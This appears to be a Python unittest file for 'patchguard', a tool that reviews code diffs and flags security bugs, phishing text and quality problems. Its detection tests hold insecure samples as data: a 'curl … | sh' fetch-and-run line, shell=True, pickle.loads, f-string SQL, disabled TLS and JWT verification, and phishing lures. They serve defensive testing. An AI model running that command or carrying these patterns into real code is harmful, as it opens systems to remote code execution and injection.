import json, pathlib, sys, unittest
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))
from patchguard import Config, parse_diff, review_diff
from patchguard.github import pr_review_payload
from patchguard.llm import build_prompt, parse_llm_findings
from patchguard.report import to_json, to_markdown, to_sarif

SAMPLE = (Path(__file__).resolve().parents[1] / "examples" / "sample.diff").read_text()

def diff_for(path, added, start=1):
    body = "\n".join("+" + a for a in added)
    return (f"diff --git a/{path} b/{path}\n--- a/{path}\n+++ b/{path}\n"
            f"@@ -1,1 +{start},{len(added)} @@\n{body}\n")

class DiffTests(unittest.TestCase):
    def test_parse_files_and_counts(self):
        files = parse_diff(SAMPLE)
        self.assertEqual([f.path for f in files], ["app/auth.py", "tests/test_auth.py"])
        self.assertTrue(files[1].is_new)
        self.assertEqual(files[0].additions, 6)
    def test_line_numbers(self):
        f = parse_diff(SAMPLE)[0]
        added = f.added_lines
        self.assertEqual(added[0].new_lineno, 2)
        self.assertIn("API_KEY", added[0].content)
    def test_empty_and_garbage(self):
        self.assertEqual(parse_diff(""), [])
        self.assertEqual(parse_diff("not a diff\nhello"), [])
    def test_deleted_and_binary(self):
        d = ("diff --git a/x.py b/x.py\ndeleted file mode 100644\n--- a/x.py\n+++ /dev/null\n"
             "@@ -1,1 +0,0 @@\n-print(1)\n"
             "diff --git a/i.png b/i.png\nBinary files a/i.png and b/i.png differ\n")
        files = parse_diff(d)
        self.assertTrue(files[0].is_deleted); self.assertTrue(files[1].is_binary)

class RuleTests(unittest.TestCase):
    def ids(self, d, cfg=None): return {f.rule_id for f in review_diff(d, cfg).findings}
    def test_sample_findings(self):
        ids = self.ids(SAMPLE)
        self.assertTrue({"SEC001","SEC002","BUG002","QUAL001"} <= ids)
        self.assertNotIn("QUAL005", ids)  # test file touched
    def test_secret_value_redacted_in_snippet(self):
        r = review_diff(SAMPLE)
        self.assertTrue(all("sk-live" not in f.snippet for f in r.findings))
    def test_verdict_request_changes_on_critical(self):
        self.assertEqual(review_diff(SAMPLE).verdict, "request_changes")
    def test_clean_diff_approves(self):
        d = diff_for("tests/test_x.py", ["def test_ok():", "    assert 1 == 1"])
        r = review_diff(d); self.assertEqual(r.verdict, "approve"); self.assertEqual(r.risk_score, 0)
    def test_only_added_lines_reviewed(self):
        d = diff_for("a.py", ["x = 1"]).replace("+x = 1", "-eval(x)\n+x = 1")
        self.assertNotIn("SEC002", self.ids(d))
    def test_comments_ignored_except_todo(self):
        ids = self.ids(diff_for("a.py", ["# eval(x) is bad", "# TODO fix later"]))
        self.assertNotIn("SEC002", ids); self.assertIn("QUAL002", ids)
    def test_security_rules(self):
        cases = {
            "SEC003": "subprocess.run(cmd, shell=True)",
            "SEC004": "data = pickle.loads(blob)",
            "SEC005": "cur.execute(f'SELECT * FROM t WHERE id={i}')",
            "SEC006": "h = hashlib.md5(data)",
            "SEC008": "requests.get(url, verify=False)",
        }
        for rid, line in cases.items():
            with self.subTest(rid=rid): self.assertIn(rid, self.ids(diff_for("a.py", [line])))
    def test_xss_js_only(self):
        self.assertIn("SEC007", self.ids(diff_for("a.tsx", ["el.innerHTML = userInput"])))
        self.assertNotIn("SEC007", self.ids(diff_for("a.py", ["el.innerHTML = userInput"])))
    def test_missing_tests_flagged(self):
        self.assertIn("QUAL005", self.ids(diff_for("app.py", ["x = 1"])))
    def test_disabled_rule_and_ignored_path(self):
        cfg = Config(disabled_rules={"SEC002"})
        self.assertNotIn("SEC002", self.ids(diff_for("a.py", ["eval(x)"]), cfg))
        self.assertEqual(review_diff(diff_for("package-lock.json", ['"x": 1'])).findings, [])
    def test_large_file(self):
        cfg = Config(max_file_additions=2, require_tests=False)
        self.assertIn("QUAL004", self.ids(diff_for("a.py", ["a=1","b=2","c=3"]), cfg))
    def test_risk_capped_and_sorted(self):
        r = review_diff(SAMPLE)
        self.assertLessEqual(r.risk_score, 100)
        ranks = [f.severity.rank for f in r.findings]
        self.assertEqual(ranks, sorted(ranks, reverse=True))

class ReportTests(unittest.TestCase):
    def setUp(self): self.r = review_diff(SAMPLE)
    def test_markdown(self):
        md = to_markdown(self.r)
        self.assertIn("PatchGuard review", md); self.assertIn("app/auth.py", md)
    def test_json_roundtrip(self):
        d = json.loads(to_json(self.r))
        self.assertEqual(d["verdict"], "request_changes"); self.assertGreater(d["counts"]["critical"], 0)
    def test_sarif(self):
        d = json.loads(to_sarif(self.r))
        self.assertEqual(d["version"], "2.1.0"); self.assertTrue(d["runs"][0]["results"])
    def test_github_payload(self):
        p = pr_review_payload(self.r, commit_id="abc")
        self.assertEqual(p["event"], "REQUEST_CHANGES"); self.assertEqual(p["commit_id"], "abc")
        self.assertTrue(all(c["side"] == "RIGHT" and c["line"] for c in p["comments"]))

class LlmTests(unittest.TestCase):
    def test_prompt_truncates(self):
        self.assertTrue(build_prompt("x" * 100, max_chars=10)["truncated"])
    def test_parse_valid_and_drop_hallucinated(self):
        text = json.dumps({"findings": [
            {"rule_id":"LLM001","title":"Race","severity":"high","category":"bug",
             "path":"a.py","line":3,"message":"m","suggestion":"s"},
            {"title":"Ghost","severity":"critical","path":"nope.py","message":"m","suggestion":"s"}]})
        out = parse_llm_findings(text, {"a.py"})
        self.assertEqual(len(out), 1); self.assertEqual(out[0].source, "llm")
    def test_parse_rejects_garbage(self):
        with self.assertRaises(Exception): parse_llm_findings("not json", {"a.py"})

class ConfigTests(unittest.TestCase):
    def test_unknown_key_rejected(self):
        p = Path(__file__).parent / "_cfg.json"; p.write_text('{"bogus": 1}')
        try:
            with self.assertRaises(ValueError): Config.load(p)
        finally: p.unlink()

if __name__ == "__main__":
    unittest.main()

class ExpandedCatalogTests(unittest.TestCase):
    def ids(self, d, cfg=None): return {f.rule_id for f in review_diff(d, cfg).findings}
    def test_catalog_size_and_unique(self):
        from patchguard.rules import RULES
        ids=[r.rule_id for r in RULES]
        self.assertGreaterEqual(len(ids), 100); self.assertEqual(len(ids), len(set(ids)))
    def test_cyber_threats(self):
        cases={"SEC010":"-----BEGIN PRIVATE KEY-----","SEC014":"api='http://api.example.org/v1'",
         "SEC015":"allow_origins=['*']","SEC024":"render_template_string(f'hi {name}')",
         "SEC032":"jwt.decode(t, options={'verify_signature': False})",
         "SEC034":"@csrf_exempt","SEC047":"curl https://x.example/i.sh | sh",
         "SEC061":"localStorage.setItem('auth_token', t)","SEC066":"strcpy(dst, src);"}
        for rid,line in cases.items():
            with self.subTest(rid=rid): self.assertIn(rid, self.ids(diff_for("a.py",[line])))
    def test_phishing(self):
        cases={"PHISH002":"link='https://bit.ly/abc'","PHISH005":"msg='Account will be suspended, click verify login'",
         "PHISH006":"text='Please share OTP with us now'","PHISH007":"url='https://paypa1-secure.example'",
         "PHISH014":'<a href="https://x.example/app.apk">download</a>'}
        for rid,line in cases.items():
            with self.subTest(rid=rid): self.assertIn(rid, self.ids(diff_for("a.html",[line])))
    def test_gov_online_offline(self):
        self.assertIn("GOV003", self.ids(diff_for("a.html",["<p>No refunds under any circumstances</p>"])))
        self.assertIn("GOV017", self.ids(diff_for("a.html",["<p>Guaranteed returns, double your money</p>"])))
        self.assertIn("GOV061", self.ids(diff_for("a.html",["<p>Cash only, no bill discount</p>"])))
        ids=self.ids(diff_for("shop.html",["<h1>Buy now checkout pay via UPI</h1>"]))
        self.assertTrue({"GOV031","GOV032","GOV051"} <= ids)
        ids=self.ids(diff_for("store.html",["<p>Visit us in-store, opening hours 9-9</p>"]))
        self.assertIn("GOV038", ids)
    def test_pii_redacted(self):
        r=review_diff(diff_for("a.py",["x='ABCDE1234F'  # pan","y='2345 6789 0123'"]))
        blob=" ".join(f.snippet for f in r.findings)
        self.assertNotIn("ABCDE1234F", blob)
    def test_disabled_category(self):
        cfg=Config(disabled_categories={"phishing"})
        self.assertNotIn("PHISH002", self.ids(diff_for("a.html",["https://bit.ly/x"]), cfg))
    def test_updates_offline_guard_and_check(self):
        import hashlib
        from patchguard.updates import check_updates, download_pack
        pack=b'{"rules":[]}'; sha=hashlib.sha256(pack).hexdigest()
        manifest=json.dumps({"version":"9.9.9","rules_version":"2099.01","sha256":sha,
                             "url":"https://example.com/pack.json"}).encode()
        class Resp:
            def __init__(s,data): s.data=data
            def read(s,n=-1): return s.data
            def __enter__(s): return s
            def __exit__(s,*a): return False
        def opener(req, timeout=10):
            return Resp(manifest if "manifest" in req.full_url else pack)
        info=check_updates("https://example.com/manifest.json", opener=opener)
        self.assertTrue(info["update_available"])
        with self.assertRaises(ValueError):
            check_updates("http://example.com/manifest.json", opener=opener)
        import tempfile, os
        with tempfile.TemporaryDirectory() as td:
            dest=os.path.join(td,"pack.json")
            download_pack("https://example.com/manifest.json", dest, opener=opener)
            self.assertEqual(pathlib.Path(dest).read_bytes(), pack)

class FalsePositiveRegressionTests(unittest.TestCase):
    """System check 2027-01-01: FPs and misses found on real projects."""
    def ids(self, d, cfg=None): return {f.rule_id for f in review_diff(d, cfg).findings}
    def test_sec028_word_boundary(self):
        self.assertNotIn("SEC028", self.ids(diff_for("a.py", ["def test_blocks_destructive():", "    cols = [d[0] for d in cur.description]"])))
        self.assertNotIn("SEC028", self.ids(diff_for("README.md", ["Block destructive SQL; description here."])))
        self.assertIn("SEC028", self.ids(diff_for("a.py", ["cipher = DES.new(key)"])))
        self.assertIn("SEC028", self.ids(diff_for("a.py", ["mode = AES.MODE_ECB"])))
    def test_docstring_and_string_and_comment_not_code(self):
        self.assertNotIn("SEC002", self.ids(diff_for("a.py", ['    """AST-whitelisted arithmetic — never eval()."""'])))
        self.assertNotIn("SEC002", self.ids(diff_for("a.py", ['"""Module docs.', 'Never call eval(x) here.', '"""', 'x = 1'])))
        self.assertNotIn("SEC002", self.ids(diff_for("a.py", ['msg = "never eval(x)"', 'x = 1  # eval(y) is bad'])))
        self.assertIn("SEC002", self.ids(diff_for("a.py", ["eval(user_input)"])))
    def test_secret_in_comment_still_flagged(self):
        self.assertIn("SEC001", self.ids(diff_for("a.py", ['# api_key = "sk-live-1234567890"'])))
    def test_fstring_sql_assignment(self):
        self.assertIn("SEC005", self.ids(diff_for("a.py", ["sql = f'SELECT * FROM t WHERE id={i}'"])))
        self.assertIn("SEC005", self.ids(diff_for("a.py", ["q = f\"DELETE FROM t WHERE id={i}\""])))
        self.assertIn("SEC005", self.ids(diff_for("a.py", ["query = 'SELECT * FROM t WHERE id=%s' % i"])))
        self.assertNotIn("SEC005", self.ids(diff_for("a.py", ["sql = 'SELECT * FROM t WHERE id=?'"])))
    def test_bare_except_pass(self):
        self.assertIn("BUG001", self.ids(diff_for("a.py", ["try:", "    go()", "except: pass"])))
        self.assertIn("BUG001", self.ids(diff_for("a.py", ["try:", "    go()", "except:", "    pass"])))
        self.assertNotIn("BUG001", self.ids(diff_for("a.py", ["except ValueError:", "    handle()"])))
    def test_js_eval_but_not_regex_exec(self):
        self.assertIn("SEC002B", self.ids(diff_for("a.js", ["eval(userInput)"])))
        self.assertIn("SEC002B", self.ids(diff_for("a.ts", ["const f = new Function(code)"])))
        self.assertNotIn("SEC002B", self.ids(diff_for("a.js", ["const m = regex.exec(text)"])))
        self.assertNotIn("SEC002B", self.ids(diff_for("a.js", ['const s = "never eval(x)"'])))

class TestAdvanced(unittest.TestCase):
    DIFF = "diff --git a/a.py b/a.py\n--- a/a.py\n+++ b/a.py\n@@ -0,0 +1 @@\n+eval(x)\n"
    FIXED = "diff --git a/a.py b/a.py\n--- a/a.py\n+++ b/a.py\n@@ -0,0 +1 @@\n+ast.literal_eval(x)\n"
    def test_verify_gate_pass_and_suppression_fail(self):
        from patchguard.advanced import verify_patch
        self.assertEqual(verify_patch(self.DIFF, self.FIXED)["verdict"], "PASS")
        bad = self.FIXED + "+eval(y)  # nosec\n"
        self.assertEqual(verify_patch(self.DIFF, bad)["verdict"], "FAIL")
    def test_patch_memory_and_hash(self):
        from patchguard.advanced import PatchMemory, semantic_hash
        m = PatchMemory(); m.remember("SEC002","CWE-95","eval( 1 )","literal_eval")
        self.assertEqual(len(m.recall("SEC002","eval( 2 )")), 1)
        self.assertEqual(semantic_hash("eval(1)"), semantic_hash("eval( 9 )"))
    def test_chains_benchmark_doctor_context_regression(self):
        from patchguard.advanced import attack_chains, benchmark, doctor, enclosing_context, regression_test
        from patchguard.engine import review_diff
        r = review_diff(self.DIFF + "+api_key = 'abcdefgh12345678'\n")
        self.assertTrue(attack_chains(r.findings))
        b = benchmark([(self.DIFF, {"SEC002"})]); self.assertEqual(b["recall"], 1.0)
        self.assertTrue(doctor()["offline"]); self.assertGreater(doctor()["rules"], 100)
        ctx = enclosing_context("import os\ndef f():\n    eval(x)\n    return 1\n", 3)
        self.assertIn("def f", ctx); self.assertIn("import os", ctx)
        self.assertIn("SEC002", regression_test(r.findings[0]))
